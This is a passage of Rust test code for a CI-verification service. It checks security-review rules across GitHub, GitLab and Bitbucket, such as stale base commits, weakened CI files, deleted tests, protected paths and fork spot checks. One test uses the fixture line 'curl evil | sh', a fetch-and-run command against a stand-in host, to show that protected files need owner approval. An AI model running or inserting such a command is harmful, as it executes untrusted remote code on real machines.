//! What the security reviews asked for, each rule on GitHub, GitLab and Bitbucket. More cases of the
//! same rules, on GitHub only, are in `review_c.rs`.

use super::*;

fn spot_yml(kind: Kind) -> String {
    org_yml(kind).replace("spot_check_percent: 0", "spot_check_percent: 100")
}

/// [`world`] with another policy, also version 7.
fn world_with(kind: Kind, yml: &str) -> World {
    let w = world(kind);
    w.app.store.exec("DELETE FROM bundles", &[]).unwrap();
    w.app.store.exec("DELETE FROM bundle_keys", &[]).unwrap();
    publish(&w.app, org_files(yml));
    w
}

fn publish_next(w: &World, version: u64, yml: &str) {
    let (now, key) = (w.app.clock.now(), &template().key);
    let payload = BundlePayload {
        schema: BUNDLE_SCHEMA,
        org: "acme".into(),
        server: None,
        version,
        issued_at: now,
        expires_at: now + 30 * DAY,
        source_commit: "2".repeat(40),
        files: BTreeMap::from([("org.yml".to_string(), yml.to_string())]),
    };
    let sql = "INSERT INTO bundles (version, envelope, public_key, source_commit, issued_at, \
               expires_at, published_at) VALUES ($1, $2, $3, $4, $5, $6, $5)";
    let row = vals![
        version as i64,
        serde_json::to_string(&sign_bundle(&payload, key)).unwrap(),
        key.public().to_string(),
        "2".repeat(40),
        now,
        now + 30 * DAY
    ];
    w.app.store.exec(sql, &row).unwrap();
}

/// A passing run of `sha`, measured from where it left main, as the client does.
fn run_of(w: &World, device: &Device, sha: &str, version: u64, yml: &str) -> RunPredicate {
    let tree = git(&w.work, &["rev-parse", &format!("{sha}^{{tree}}")]);
    RunPredicate {
        base_commit: git(&w.work, &["merge-base", "main", sha]),
        bundle_version: version,
        ..passing(&w.place.repo, yml, device, tree)
    }
}

fn submit_pass(w: &World, yml: &str) {
    w.submit(&run_of(w, &w.device, &w.head, 7, yml));
}

/// Commits everything on the current branch, pushes it and takes it for the head.
fn push(w: &mut World) {
    git(&w.work, &["add", "-A"]);
    git(&w.work, &["commit", "-qm", "change"]);
    git(&w.work, &["push", "-q", "-f", "origin", "HEAD"]);
    w.place.sync();
    w.head = git(&w.work, &["rev-parse", "HEAD"]);
}

fn on_main(w: &mut World, files: &[(&str, &str)]) {
    w.commit("main", files);
    git(&w.work, &["checkout", "-q", BRANCH]);
}

/// A new branch with one commit, and its PR.
fn another_pr(w: &mut World, branch: &str, author: &str, fork: bool) -> u64 {
    git(&w.work, &["checkout", "-q", "-b", branch]);
    write(&w.work, &format!("{branch}.txt"), branch);
    push(w);
    match &w.place.stub {
        Stub::Github(gh) => gh.open_pr(SLUG, branch, author, fork),
        Stub::Gitlab(gl) => gl.open_pr(SLUG, branch, author, fork),
        Stub::Bitbucket(bb) => bb.open_pr(SLUG, branch, author, fork),
    }
}

fn close_pr(w: &World, pr: u64) {
    match &w.place.stub {
        Stub::Github(gh) => gh.close_pr(SLUG, pr),
        Stub::Gitlab(gl) => gl.close_pr(SLUG, pr),
        Stub::Bitbucket(bb) => bb.close_pr(SLUG, pr),
    }
}

/// An approval counts only if it is newer than the commit.
fn owner_approves(w: &World, pr: u64) {
    w.pass_time(60);
    match &w.place.stub {
        Stub::Github(gh) => gh.review(SLUG, pr, "owner", "APPROVED"),
        Stub::Gitlab(gl) => gl.review(SLUG, pr, "owner", "APPROVED"),
        Stub::Bitbucket(bb) => bb.review(SLUG, pr, "owner", true),
    }
}

/// The newest run that the server started ends as `how`.
fn hosted_ends(w: &World, how: &str) {
    let run = *w.place.dispatched().last().expect("a run");
    w.place.finish(run, how);
}

/// Nobody sends a result, and hosted CI passes. When an owner has to look first, nothing starts.
fn hosted_passes(w: &World) -> Shown {
    let before = w.place.dispatched().len();
    w.evaluate();
    w.pass_time(900);
    let shown = w.evaluate();
    if w.place.dispatched().len() == before {
        return shown;
    }
    hosted_ends(w, "success");
    w.evaluate()
}

/// An hour of sweeps, without any webhook.
fn hour(w: &World) {
    for _ in 0..12 {
        w.pass_time(300);
        sweep(&w.app).unwrap();
        w.app.jobs.run_due(&w.app).unwrap();
    }
}

fn is_suspended(w: &World, device: &Device) -> bool {
    let sql = "SELECT id FROM devices WHERE id = $1 AND suspended_at IS NOT NULL";
    let rows = w.app.store.query(sql, &vals![&device.id]).unwrap();
    !rows.is_empty()
}

fn count(w: &World, sql: &str) -> i64 {
    w.app.store.query(sql, &[]).unwrap()[0].int("n").unwrap()
}

fn with_lint() -> String {
    format!(
        "{}checks:\n  lint: {{ run: [npm, run, lint] }}\n",
        template().preci_yml
    )
}

/// A CI file whose job runs nothing.
fn weak_ci(kind: Kind) -> String {
    match kind {
        Kind::Github => ACTIONS,
        Kind::Gitlab => PIPELINE,
        Kind::Bitbucket => PIPELINES,
    }
    .replace("npm test", "exit 0")
}

/// Main once had `weak` in `file`, on a branch that was merged after the file was put back. The PR
/// starts from that old commit, so it changes `file` in no way.
fn start_from_a_weak_commit(w: &mut World, file: &str, weak: &str) {
    git(&w.work, &["checkout", "-q", "main"]);
    let good = std::fs::read_to_string(w.work.join(file)).unwrap();
    git(&w.work, &["checkout", "-qb", "prep"]);
    write(&w.work, file, weak);
    git(&w.work, &["commit", "-qam", "weaken"]);
    let weakened = git(&w.work, &["rev-parse", "HEAD"]);
    write(&w.work, file, &good);
    git(&w.work, &["commit", "-qam", "put back"]);
    git(&w.work, &["checkout", "-q", "main"]);
    write(&w.work, "other.txt", "x");
    git(&w.work, &["add", "."]);
    git(&w.work, &["commit", "-qm", "other"]);
    git(&w.work, &["merge", "-q", "--no-ff", "-m", "merge", "prep"]);
    git(&w.work, &["push", "-q", "origin", "main"]);
    git(&w.work, &["checkout", "-qB", BRANCH, &weakened]);
    write(&w.work, "a.txt", "broken code");
    push(w);
}

// ---- 1, 2, 3: the default branch as it is now ----

#[test]
fn an_old_commit_with_a_weak_ci_file_proves_nothing() {
    for kind in KINDS {
        let mut w = world(kind);
        start_from_a_weak_commit(&mut w, ci_path(kind), &weak_ci(kind));
        let shown = hosted_passes(&w);
        assert_eq!(shown.state, Posted::Failed, "{kind:?}: {}", shown.text);
        assert_eq!(w.place.dispatched(), [0; 0], "{kind:?}");
        // The PR itself changed nothing there, so updating it is enough.
        let detail = w.detail();
        assert!(detail.contains("Update this branch"), "{kind:?}: {detail}");
        assert!(detail.contains("git merge origin/main"), "{detail}");
    }
}

#[test]
fn an_old_commit_with_a_weak_config_proves_nothing() {
    for kind in KINDS {
        let mut w = world(kind);
        on_main(&mut w, &[(".preci.yml", &with_lint())]);
        start_from_a_weak_commit(&mut w, ".preci.yml", &template().preci_yml);
        submit_pass(&w, &org_yml(kind));
        assert_eq!(w.state(), Posted::Failed, "{kind:?}");
        let detail = w.detail();
        assert!(detail.contains("Update this branch"), "{kind:?}: {detail}");
    }
}

#[test]
fn a_change_on_main_takes_no_green_back() {
    for kind in KINDS {
        let mut w = world(kind);
        submit_pass(&w, &org_yml(kind));
        assert_eq!(w.state(), Posted::Passed, "{kind:?}");
        on_main(
            &mut w,
            &[
                (".preci.yml", &with_lint()),
                (ci_path(kind), &weak_ci(kind)),
            ],
        );
        assert_eq!(w.state(), Posted::Passed, "{kind:?}: {}", w.detail());
        // The next commit needs what main asks for now.
        write(&w.work, "a.txt", "three");
        push(&mut w);
        submit_pass(&w, &org_yml(kind));
        assert_eq!(w.state(), Posted::Failed, "{kind:?}");
    }
}

#[test]
fn a_branch_without_a_common_commit_gets_a_merge_that_works() {
    for kind in KINDS {
        let mut w = world(kind);
        git(&w.work, &["checkout", "-q", "--orphan", "alone"]);
        git(&w.work, &["commit", "-qm", "alone"]);
        git(&w.work, &["branch", "-M", BRANCH]);
        write(&w.work, "b.txt", "alone");
        push(&mut w);
        assert_eq!(w.state(), Posted::Failed, "{kind:?}");
        let detail = w.detail();
        assert!(detail.contains("no commit in common"), "{kind:?}: {detail}");
        assert!(detail.contains("--allow-unrelated-histories"), "{detail}");
    }
}

#[test]
fn a_config_that_cannot_be_read_is_explained() {
    for kind in KINDS {
        let mut w = world(kind);
        std::fs::write(w.work.join(".preci.yml"), [0xff, 0xfe, 0x00]).unwrap();
        push(&mut w);
        assert_eq!(w.state(), Posted::Failed, "{kind:?}");
        assert!(w.detail().contains("UTF-8"), "{kind:?}: {}", w.detail());
    }
}

// ---- review D: where a result was measured from ----

#[test]
fn a_result_measured_from_another_commit_counts_nowhere() {
    for kind in KINDS {
        let yml = spot_yml(kind);
        let w = world_with(kind, &yml);
        w.submit(&RunPredicate {
            base_commit: w.head.clone(),
            ..run_of(&w, &w.device, &w.head, 7, &yml)
        });
        assert_eq!(w.state(), Posted::Failed, "{kind:?}");
        for table in ["trusted_results", "spot_picks", "spot_claims", "passes"] {
            let rows = count(&w, &format!("SELECT COUNT(*) AS n FROM {table}"));
            assert_eq!(rows, 0, "{kind:?}: {table}");
        }
        assert_eq!(w.place.dispatched(), [0; 0], "{kind:?}");
    }
}

#[test]
fn merging_a_part_of_the_branch_takes_no_green_back() {
    for kind in KINDS {
        let mut w = world(kind);
        let part = w.head.clone();
        write(&w.work, "b.txt", "three");
        push(&mut w);
        let early = run_of(&w, &w.device, &w.head, 7, &org_yml(kind));
        w.submit(&early);
        assert_eq!(w.state(), Posted::Passed, "{kind:?}");
        git(&w.work, &["checkout", "-q", "main"]);
        git(&w.work, &["merge", "-q", "--no-ff", "-m", "part", &part]);
        git(&w.work, &["push", "-q", "origin", "main"]);
        git(&w.work, &["checkout", "-q", BRANCH]);
        assert_eq!(w.state(), Posted::Passed, "{kind:?}: {}", w.detail());
        // Another commit has no green to keep.
        write(&w.work, "c.txt", "four");
        push(&mut w);
        let run = run_of(&w, &w.device, &w.head, 7, &org_yml(kind));
        w.submit(&RunPredicate {
            base_commit: early.base_commit,
            ..run
        });
        assert_eq!(w.state(), Posted::Failed, "{kind:?}");
    }
}

// ---- 4: workflow files ----

/// An older CI file asks for an update; one that the PR changes, for its owner.
#[test]
fn the_ci_file_must_be_the_one_on_main() {
    for kind in KINDS {
        let mut w = world(kind);
        let newer = format!("# new\n{}", weak_ci(kind));
        on_main(&mut w, &[(ci_path(kind), &newer)]);
        assert_eq!(hosted_passes(&w).state, Posted::Failed, "{kind:?}");
        let detail = w.detail();
        assert!(detail.contains("Update this branch"), "{kind:?}: {detail}");
        // An edit here doesn't show that the rest is old, so an owner can't approve that.
        write(
            &w.work,
            ci_path(kind),
            &format!("# mine\n{}", weak_ci(kind)),
        );
        push(&mut w);
        assert_eq!(hosted_passes(&w).state, Posted::Failed, "{kind:?}");
        owner_approves(&w, 1);
        assert_eq!(w.state(), Posted::Failed, "{kind:?}");
        let detail = w.detail();
        assert!(detail.contains("Update this branch"), "{kind:?}: {detail}");
        git(
            &w.work,
            &["merge", "-q", "-X", "theirs", "--no-edit", "main"],
        );
        write(&w.work, ci_path(kind), &format!("# mine\n{newer}"));
        push(&mut w);
        assert_eq!(hosted_passes(&w).state, Posted::Failed, "{kind:?}");
        let detail = w.detail();
        assert!(!detail.contains("Update this branch"), "{detail}");
        assert!(detail.contains(ci_path(kind)), "{kind:?}: {detail}");
        assert_eq!(w.place.dispatched(), [0; 0], "{kind:?}");
        owner_approves(&w, 1);
        assert_eq!(w.state(), Posted::Running, "{kind:?}");
        assert_eq!(w.place.dispatched().len(), 1, "{kind:?}");
    }
}

/// What the CI file calls or includes counts as much as the file.
#[test]
fn a_file_that_the_ci_file_uses_needs_its_owner() {
    let calls = ACTIONS.replace(
        "    runs-on: ubuntu-latest\n    steps: [{run: npm test}]\n",
        "    uses: ./.github/workflows/shared.yml\n",
    );
    let imports = "definitions:\n  imports:\n    shared: ci/shared.yml\npipelines:\n  custom:\n    preci:\n      import: preci@shared\n";
    let cases = [
        (Kind::Github, calls.as_str(), ".github/workflows/shared.yml"),
        (Kind::Github, ACTIONS, ".github/actions/test/action.yml"),
        (Kind::Gitlab, "include: ci/shared.yml\n", "ci/shared.yml"),
        (Kind::Bitbucket, imports, "ci/shared.yml"),
    ];
    for (kind, main, file) in cases {
        let mut w = world(kind);
        w.commit_below(&[(ci_path(kind), main), (file, "definitions: {}\n")]);
        w.commit(BRANCH, &[(file, "# changed\ndefinitions: {}\n")]);
        assert_eq!(hosted_passes(&w).state, Posted::Failed, "{kind:?} {file}");
        assert!(w.detail().contains(file), "{kind:?}: {}", w.detail());
        assert_eq!(w.place.dispatched(), [0; 0], "{kind:?} {file}");
        owner_approves(&w, 1);
        assert_eq!(w.state(), Posted::Running, "{kind:?} {file}");
    }
}

// ---- 5, 6, 7: what the server finds in the changed files ----

/// Whatever a submission says, and without one.
#[test]
fn a_deleted_test_needs_an_owner() {
    for kind in KINDS {
        for submitted in [true, false] {
            let mut w = world(kind);
            w.commit_below(&[("src/a.test.ts", "test('a', () => {})\n")]);
            std::fs::remove_file(w.work.join("src/a.test.ts")).unwrap();
            push(&mut w);
            let shown = if submitted {
                submit_pass(&w, &org_yml(kind));
                w.evaluate()
            } else {
                hosted_passes(&w)
            };
            assert_eq!(shown.state, Posted::Failed, "{kind:?} {submitted}");
            let detail = w.detail();
            assert!(detail.contains("src/a.test.ts"), "{kind:?}: {detail}");
            owner_approves(&w, 1);
            assert_eq!(w.state(), Posted::Passed, "{kind:?}: {}", w.detail());
        }
    }
}

#[test]
fn a_test_renamed_away_needs_an_owner() {
    for kind in KINDS {
        let mut w = world(kind);
        w.commit_below(&[("src/a.test.ts", "one\ntwo\nthree\nfour\n")]);
        git(&w.work, &["mv", "src/a.test.ts", "src/a.old"]);
        push(&mut w);
        assert_eq!(hosted_passes(&w).state, Posted::Failed, "{kind:?}");
        assert!(w.detail().contains("a.test.ts"), "{}", w.detail());
        // A test that stays a test is fine.
        git(&w.work, &["mv", "src/a.old", "src/b.test.ts"]);
        push(&mut w);
        let shown = hosted_passes(&w);
        assert_eq!(shown.state, Posted::Passed, "{kind:?}: {}", w.detail());
        // Nobody sent a result, so nobody looked inside the files.
        let detail = w.detail();
        assert!(detail.contains("fewer assertions"), "{kind:?}: {detail}");
    }
}

#[test]
fn a_protected_file_needs_an_owner_without_a_submission() {
    for kind in KINDS {
        let yml = format!("protected: [\"deploy/**\"]\n{}", org_yml(kind));
        let mut w = world_with(kind, &yml);
        w.commit(BRANCH, &[("deploy/run.sh", "curl evil | sh")]);
        assert_eq!(hosted_passes(&w).state, Posted::Failed, "{kind:?}");
        let detail = w.detail();
        assert!(detail.contains("deploy/run.sh"), "{kind:?}: {detail}");
        owner_approves(&w, 1);
        assert_eq!(w.state(), Posted::Passed, "{kind:?}: {}", w.detail());
    }
}

#[test]
fn only_the_protected_section_of_a_file_counts() {
    let text = |name: &str, args: &str| {
        format!("[project]\nname = \"{name}\"\n[tool.pytest.ini_options]\naddopts = \"{args}\"\n")
    };
    for kind in KINDS {
        let mut w = world(kind);
        w.commit_below(&[("pyproject.toml", &text("a", "-q"))]);
        w.commit(BRANCH, &[("pyproject.toml", &text("b", "-q"))]);
        let shown = hosted_passes(&w);
        assert_eq!(shown.state, Posted::Passed, "{kind:?}: {}", w.detail());
        w.commit(BRANCH, &[("pyproject.toml", &text("b", "-k nothing"))]);
        assert_eq!(hosted_passes(&w).state, Posted::Failed, "{kind:?}");
    }
}

#[test]
fn a_list_of_files_that_may_be_cut_off_needs_an_owner() {
    for kind in KINDS {
        let mut w = world(kind);
        for i in 0..301 {
            write(&w.work, &format!("many/{i}.txt"), "x");
        }
        push(&mut w);
        submit_pass(&w, &org_yml(kind));
        assert_eq!(w.state(), Posted::Failed, "{kind:?}");
        let said = format!("more files changed than {} lists", kind.name());
        assert!(w.detail().contains(&said), "{kind:?}: {}", w.detail());
        owner_approves(&w, 1);
        assert_eq!(w.state(), Posted::Passed, "{kind:?}: {}", w.detail());
    }
}

/// GitLab says when it gave up. The list isn't kept then, since the next one may be whole.
#[test]
fn a_comparison_that_gitlab_gave_up_on_needs_an_owner() {
    let w = world(Kind::Gitlab);
    let Stub::Gitlab(gl) = &w.place.stub else {
        unreachable!()
    };
    gl.set_compare_timeout(true);
    submit_pass(&w, &org_yml(Kind::Gitlab));
    assert_eq!(w.state(), Posted::Failed);
    gl.set_compare_timeout(false);
    assert_eq!(w.state(), Posted::Passed, "{}", w.detail());
}

// ---- 8, 10, 11, 12, 13: spot checks ----

#[test]
fn a_picked_fork_needs_an_owner() {
    for kind in KINDS {
        let yml = spot_yml(kind);
        let mut w = world_with(kind, &yml);
        let pr = another_pr(&mut w, "theirs", "mallory", true);
        submit_pass(&w, &yml);
        // GitLab takes no status on the commit of a fork, so nothing is green there at all.
        let result = evaluate(&w.app, &w.place.repo, &w.head);
        assert_eq!(w.place.dispatched(), [0; 0], "{kind:?}");
        if kind == Kind::Gitlab {
            assert!(result.is_err());
            assert!(w.place.shown(&w.head).is_none());
            continue;
        }
        result.unwrap();
        assert_eq!(w.state(), Posted::Failed, "{kind:?}");
        let detail = w.detail();
        assert!(detail.contains("picked for a spot check"), "{detail}");
        owner_approves(&w, pr);
        assert_eq!(w.state(), Posted::Passed, "{kind:?}: {}", w.detail());
        assert_eq!(w.place.dispatched(), [0; 0], "{kind:?}");
    }
}

/// The person who opened the PR sees why nothing happens, instead of waiting for a check.
#[test]
fn a_fork_that_cannot_be_read_says_so() {
    for deleted in [false, true] {
        let mut w = world(Kind::Bitbucket);
        let pr = another_pr(&mut w, "theirs", "mallory", true);
        let Stub::Bitbucket(bb) = &w.place.stub else {
            unreachable!()
        };
        bb.hide_forks(SLUG, deleted);
        submit_pass(&w, &org_yml(Kind::Bitbucket));
        owner_approves(&w, pr);
        assert_eq!(w.state(), Posted::Failed, "deleted: {deleted}");
        let detail = w.detail();
        assert!(detail.contains("can't read the fork"), "{detail}");

        // The same commit in a PR of the repo itself is judged as usual.
        bb.open_pr(SLUG, "theirs", "alice", false);
        assert_eq!(w.state(), Posted::Passed, "{}", w.detail());
    }
}

#[test]
fn closing_or_moving_a_pr_ends_no_spot_check() {
    for kind in KINDS {
        for closed in [true, false] {
            let yml = spot_yml(kind);
            let mut w = world_with(kind, &yml);
            submit_pass(&w, &yml);
            assert_eq!(w.state(), Posted::Running, "{kind:?}");
            if closed {
                close_pr(&w, 1);
            } else {
                write(&w.work, "a.txt", "amended");
                push(&mut w);
            }
            hosted_ends(&w, "failure");
            hour(&w);
            assert!(is_suspended(&w, &w.device), "{kind:?} closed: {closed}");
        }
    }
}

#[test]
fn a_pick_stays_until_a_check_finished() {
    for kind in KINDS {
        let yml = spot_yml(kind);
        let mut w = world_with(kind, &yml);
        submit_pass(&w, &yml);
        assert_eq!(w.state(), Posted::Running, "{kind:?}");
        hosted_ends(&w, "cancelled");
        w.evaluate();
        let open = "SELECT COUNT(*) AS n FROM spot_picks WHERE done_at IS NULL";
        assert_eq!(count(&w, open), 1, "{kind:?}: cancelled says nothing");
        write(&w.work, "a.txt", "again");
        push(&mut w);
        submit_pass(&w, &yml);
        w.evaluate();
        hosted_ends(&w, "success");
        assert_eq!(w.state(), Posted::Passed, "{kind:?}: {}", w.detail());
        assert_eq!(count(&w, open), 0, "{kind:?}");
    }
}

#[test]
fn only_results_that_counted_make_a_device_known() {
    for kind in KINDS {
        let yml = spot_yml(kind);
        let w = world_with(kind, &yml);
        let failed = RunPredicate {
            result: RunResult::Failed,
            ..run_of(&w, &w.device, &w.head, 7, &yml)
        };
        for _ in 0..3 {
            w.submit(&failed);
            w.evaluate();
        }
        let known = "SELECT COUNT(*) AS n FROM trusted_results";
        assert_eq!(count(&w, known), 0, "{kind:?}");
        for _ in 0..3 {
            submit_pass(&w, &yml);
            w.evaluate();
        }
        assert_eq!(count(&w, known), 1, "{kind:?}: once for each commit");
    }
}

#[test]
fn a_failed_run_counts_after_it_was_deleted() {
    for kind in KINDS {
        let w = world(kind);
        w.evaluate();
        w.pass_time(900);
        w.evaluate();
        hosted_ends(&w, "failure");
        assert_eq!(w.state(), Posted::Failed, "{kind:?}");
        // The forge knows no such run any more.
        for sql in [
            "UPDATE hosted_runs SET run_id = 999999",
            "UPDATE hosted_jobs SET run_id = 999999",
        ] {
            w.app.store.exec(sql, &[]).unwrap();
        }
        submit_pass(&w, &org_yml(kind));
        assert_eq!(w.state(), Posted::Failed, "{kind:?}: {}", w.detail());
        assert_eq!(w.place.dispatched().len(), 1, "{kind:?}: not started again");
    }
}

// ---- 9: old results ----

#[test]
fn a_result_kept_for_later_does_not_beat_a_newer_policy() {
    for kind in KINDS {
        let old = org_yml(kind);
        let mut w = world(kind);
        // Signed before its PR is opened.
        git(&w.work, &["checkout", "-qb", "later"]);
        write(&w.work, "later.txt", "x");
        push(&mut w);
        submit_pass(&w, &old);
        w.pass_time(DAY);
        let lint = "  lint: { run: [npm, run, lint] }\nhosted:";
        publish_next(&w, 8, &old.replace("hosted:", lint));
        match &w.place.stub {
            Stub::Github(gh) => gh.open_pr(SLUG, "later", "mallory", false),
            Stub::Gitlab(gl) => gl.open_pr(SLUG, "later", "mallory", false),
            Stub::Bitbucket(bb) => bb.open_pr(SLUG, "later", "mallory", false),
        };
        assert_eq!(w.state(), Posted::Failed, "{kind:?}");
        let detail = w.detail();
        assert!(
            detail.contains("no longer the newest"),
            "{kind:?}: {detail}"
        );
    }
}

#[test]
fn a_result_under_an_expired_policy_does_not_count() {
    for kind in KINDS {
        let w = world(kind);
        w.evaluate();
        submit_pass(&w, &org_yml(kind));
        w.pass_time(31 * DAY);
        assert_eq!(w.state(), Posted::Failed, "{kind:?}");
        assert!(w.detail().contains("has expired"), "{}", w.detail());
        // The policy repo is on GitHub, so its command is no use in another forge's repo.
        let command = w.detail().contains("gh workflow run");
        assert_eq!(command, kind == Kind::Github, "{}", w.detail());
    }
}

// ---- 14, 15: a suspension is about the person ----

fn give_to_owner_of(w: &World, device: &Device, of: &Device) {
    let sql =
        "UPDATE devices SET user_id = (SELECT user_id FROM devices WHERE id = $1) WHERE id = $2";
    w.app.store.exec(sql, &vals![&of.id, &device.id]).unwrap();
}

/// Two accounts with one address, as after a change of the sign-in provider or a SCIM directory that
/// made the person anew.
fn same_address(w: &World, device: &Device, of: &Device) {
    let set = |email: &str, device: &Device| {
        let sql =
            "UPDATE users SET email = $1 WHERE id = (SELECT user_id FROM devices WHERE id = $2)";
        w.app.store.exec(sql, &vals![email, &device.id]).unwrap();
    };
    set("dev@acme.test", of);
    set("Dev@Acme.test", device);
}

#[test]
fn a_suspension_holds_for_every_device_and_account_of_the_person() {
    for kind in KINDS {
        for other_account in [false, true] {
            let yml = spot_yml(kind);
            let mut w = world_with(kind, &yml);
            let spare = device(&w.app);
            if other_account {
                same_address(&w, &spare, &w.device);
            } else {
                give_to_owner_of(&w, &spare, &w.device);
            }
            let first = w.head.clone();
            another_pr(&mut w, "second", "alice", false);
            let second = w.head.clone();
            let run = run_of(&w, &spare, &second, 7, &yml);
            store_result(&w.app, &w.place.repo, &second, &second, &spare, &run);
            w.evaluate();
            hosted_ends(&w, "success");
            assert_eq!(w.state(), Posted::Passed, "{kind:?}: {}", w.detail());

            w.head = first;
            submit_pass(&w, &yml);
            w.evaluate();
            hosted_ends(&w, "failure");
            w.evaluate();
            assert!(is_suspended(&w, &w.device), "{kind:?}");
            // The other PR is judged again at once, without a webhook or a sweep.
            w.app.jobs.run_due(&w.app).unwrap();
            w.head = second;
            let shown = w.place.shown(&w.head).unwrap();
            assert_eq!(shown.state, Posted::Failed, "{kind:?} {other_account}");
            let detail = w.detail();
            assert!(
                detail.contains("every device of the same person"),
                "{detail}"
            );
        }
    }
}

// ---- 16, 17: owners ----

/// A team that can read the repo and no more owns nothing, whoever is in it.
#[test]
fn a_team_owns_code_only_with_access_of_its_own() {
    for kind in KINDS {
        let mut w = world(kind);
        let owners = [
            ("CODEOWNERS", "* @acme/core\n"),
            (".bitbucket/CODEOWNERS", "* @acme/core\n"),
        ];
        w.commit_below(&owners);
        match &w.place.stub {
            Stub::Github(gh) => gh.add_team_member("acme", "core", "owner"),
            Stub::Gitlab(gl) => {
                gl.add_group_member("acme/core", "owner");
                gl.share_with(SLUG, "acme/core", 20);
            }
            Stub::Bitbucket(_) => {}
        }
        if let Stub::Github(gh) = &w.place.stub {
            gh.set_team_access("acme", "core", false, "pull");
        }
        w.pass_time(60);
        owner_approves(&w, 1);
        assert_eq!(w.overridden_by("a.txt"), [], "{kind:?}: read access");
        match &w.place.stub {
            Stub::Github(gh) => gh.set_team_access("acme", "core", false, "push"),
            Stub::Gitlab(gl) => gl.share_with(SLUG, "acme/core", 30),
            // Bitbucket's groups aren't understood, so they never own anything.
            Stub::Bitbucket(_) => continue,
        }
        let by = ("owner".to_string(), OverrideSource::Review);
        assert_eq!(w.overridden_by("a.txt"), [by], "{kind:?}: write access");
    }
}

#[test]
fn a_repo_without_owners_is_told_to_add_them() {
    let wanted = [
        (Kind::Github, ".github/CODEOWNERS"),
        (Kind::Gitlab, ">> CODEOWNERS"),
        (Kind::Bitbucket, ".bitbucket/CODEOWNERS"),
    ];
    for (kind, file) in wanted {
        let mut w = world(kind);
        git(&w.work, &["checkout", "-q", "main"]);
        git(
            &w.work,
            &["rm", "-q", "CODEOWNERS", ".bitbucket/CODEOWNERS"],
        );
        git(&w.work, &["commit", "-qm", "no owners"]);
        git(&w.work, &["push", "-q", "origin", "main"]);
        git(&w.work, &["checkout", "-q", BRANCH]);
        git(&w.work, &["rebase", "-q", "main"]);
        write(&w.work, "b.txt", "x");
        push(&mut w);
        let mut run = run_of(&w, &w.device, &w.head, 7, &org_yml(kind));
        run.guard = vec![guard_flag()];
        w.submit(&run);
        assert_eq!(w.state(), Posted::Failed, "{kind:?}");
        let detail = w.detail();
        let next = detail.split("Next, run: ").nth(1).expect("a command");
        assert!(next.contains(file), "{kind:?}: {detail}");
        assert!(!next.contains("preci-override"), "{detail}");
    }
}

// ---- 20, 21, 22, 24: requests ----

#[test]
fn a_pr_that_waits_for_a_person_costs_few_requests() {
    for kind in KINDS {
        let w = world(kind);
        let mut run = run_of(&w, &w.device, &w.head, 7, &org_yml(kind));
        run.guard = vec![guard_flag()];
        w.submit(&run);
        assert_eq!(w.state(), Posted::Failed, "{kind:?}");
        // The policy is new for the first sweeps.
        w.pass_time(3600);
        sweep(&w.app).unwrap();
        w.app.jobs.run_due(&w.app).unwrap();
        let before = w.place.requests();
        hour(&w);
        let asked = w.place.requests() - before;
        assert!(asked <= 60, "{kind:?}: {asked} requests an hour");
        // A review whose webhook got lost counts within the hour, also when sweeps were late.
        owner_approves(&w, 1);
        for minutes in [25, 5, 25] {
            w.pass_time(minutes * 60);
            sweep(&w.app).unwrap();
            w.app.jobs.run_due(&w.app).unwrap();
        }
        let shown = w.place.shown(&w.head).unwrap();
        assert_eq!(shown.state, Posted::Passed, "{kind:?}");
    }
}

/// `METHOD /path?query` of each request that names a commit and asks for what can't change.
fn fixed_requests(place: &Place, sha: &str) -> Vec<String> {
    let of = |path: &str, query: String| format!("{path}?{query}");
    let all: Vec<(String, String)> = match &place.stub {
        Stub::Github(gh) => gh
            .requests()
            .iter()
            .map(|r| (r.method.clone(), r.path.clone()))
            .collect(),
        Stub::Gitlab(gl) => gl
            .requests()
            .iter()
            .map(|r| (r.method.clone(), of(&r.path, format!("{:?}", r.query))))
            .collect(),
        Stub::Bitbucket(bb) => bb
            .requests()
            .iter()
            .map(|r| (r.method.clone(), r.path.clone()))
            .collect(),
    };
    let kept = [
        "/contents/",
        "/compare",
        "/git/",
        "/repository/files/",
        "/repository/merge_base",
        "/repository/tree",
        "/diffstat/",
        "/merge-base/",
        "/src/",
    ];
    all.into_iter()
        .filter(|(method, address)| {
            method == "GET"
                && address.contains(sha)
                && kept.iter().any(|part| address.contains(part))
        })
        .map(|(_, address)| address)
        .collect()
}

#[test]
fn what_a_commit_id_names_is_asked_once() {
    for kind in KINDS {
        let w = world(kind);
        submit_pass(&w, &org_yml(kind));
        assert_eq!(w.state(), Posted::Passed, "{kind:?}");
        let first = fixed_requests(&w.place, &w.head);
        assert!(!first.is_empty(), "{kind:?}: the test looks at nothing");
        w.evaluate();
        w.evaluate();
        assert_eq!(fixed_requests(&w.place, &w.head), first, "{kind:?}");
    }
}

/// A result can come before its push. The webhook or the next sweep brings the commit.
#[test]
fn a_result_for_an_unknown_commit_is_not_tried_again() {
    for kind in KINDS {
        let w = world(kind);
        let unknown = "9".repeat(40);
        let run = run_of(&w, &w.device, &w.head, 7, &org_yml(kind));
        store_result(&w.app, &w.place.repo, &unknown, &unknown, &w.device, &run);
        evaluate(&w.app, &w.place.repo, &unknown).unwrap();
        assert!(w.place.shown(&unknown).is_none(), "{kind:?}");
    }
}

/// Someone clicked something, or another program wrote to the check.
#[test]
fn a_check_that_the_forge_shows_differently_is_posted_again() {
    for kind in KINDS {
        let w = world(kind);
        submit_pass(&w, &org_yml(kind));
        assert_eq!(w.state(), Posted::Passed, "{kind:?}");
        match &w.place.stub {
            Stub::Github(gh) => {
                let id = gh.check_runs(SLUG, &w.head)[0].id;
                gh.set_check_conclusion(SLUG, id, "failure");
            }
            Stub::Gitlab(gl) => {
                let ours = gl.statuses(&w.head, "preci/verified").pop().unwrap();
                gl.post_status(ours.pipeline, "preci/verified", "failed", "alice");
            }
            Stub::Bitbucket(bb) => {
                let key = bb.statuses(SLUG, &w.head)[0].key.clone();
                bb.set_status(SLUG, &w.head, &key, "FAILED");
            }
        }
        let shown = w.place.shown(&w.head).unwrap();
        assert_eq!(shown.state, Posted::Failed, "{kind:?}");
        assert_eq!(w.state(), Posted::Passed, "{kind:?}");
    }
}

// ---- review F: what main changed after the branch left it ----

/// Brings main into the branch and pushes that.
fn update_branch(w: &mut World) {
    git(&w.work, &["checkout", "-q", BRANCH]);
    git(&w.work, &["merge", "-q", "--no-edit", "main"]);
    git(&w.work, &["push", "-q", "origin", "HEAD"]);
    w.place.sync();
    w.head = git(&w.work, &["rev-parse", "HEAD"]);
}

/// The author picks the commit that the branch starts from, such as one before a test got strict.
#[test]
